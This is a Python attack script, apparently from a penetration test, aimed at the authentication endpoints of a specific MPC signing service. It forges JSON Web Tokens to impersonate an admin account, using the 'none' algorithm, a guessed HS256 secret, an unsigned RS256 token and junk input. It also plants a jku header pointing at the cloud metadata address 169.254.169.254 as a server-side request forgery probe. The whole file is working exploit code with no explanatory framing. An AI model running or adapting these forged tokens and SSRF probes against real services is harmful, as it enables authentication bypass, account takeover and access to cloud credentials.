import requests,json,base64,time,hmac,hashlib
requests.packages.urllib3.disable_warnings()
B="https://mpc.surge.dev"; S=requests.Session()
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()
def jwt(h,p,secret=None):
    hs=b64u(json.dumps(h,separators=(',',':')).encode()); ps=b64u(json.dumps(p,separators=(',',':')).encode())
    if secret is None: return hs+"."+ps+"."
    return hs+"."+ps+"."+b64u(hmac.new(secret.encode(),(hs+"."+ps).encode(),hashlib.sha256).digest())
pg={"email":"admin@surge.build","email_verified":True,"sub":"u1","aud":"surge-bitviper","iss":"https://securetoken.google.com/surge-bitviper","exp":int(time.time())+3600,"iat":int(time.time()),"user_id":"u1"}
payload={"sl-mpc-setup":{"sign":{"n":3,"t":2,"message":"11"*32}},"challenges":[],"time":"x","timeout":30}
for name,t in [("none",jwt({"alg":"none","typ":"JWT"},pg)),("hs",jwt({"alg":"HS256","typ":"JWT"},pg,"secret")),("rs_nokey",jwt({"alg":"RS256","typ":"JWT"},pg)),("garbage","a.b.c")]:
    for ep in ["verify_google_jwt","register_google_jwt"]:
        body={"token":t,"payload":payload,"uuid":"admin@surge.build" if "verify" in ep else "newuser@surge.build"}
        try:
            r=S.post(B+"/auth-0/"+ep,json=body,timeout=10)
            print(ep,name,r.status_code,len(r.content),r.text[:220].replace("\n"," "))
        except Exception as e: print(ep,name,"ERR",str(e)[:50])
# jku/ssrf probe
hdr={"alg":"RS256","typ":"JWT","kid":"x","jku":"http://169.254.169.254/latest/meta-data/"}
for ep in ["verify_google_jwt"]:
    body={"token":jwt(hdr,pg),"payload":payload,"uuid":"admin@surge.build"}
    try:
        r=S.post(B+"/auth-0/"+ep,json=body,timeout=15); print("jku",ep,r.status_code,len(r.content),r.text[:200].replace("\n"," "))
    except Exception as e: print("jku",ep,"ERR",str(e)[:50])
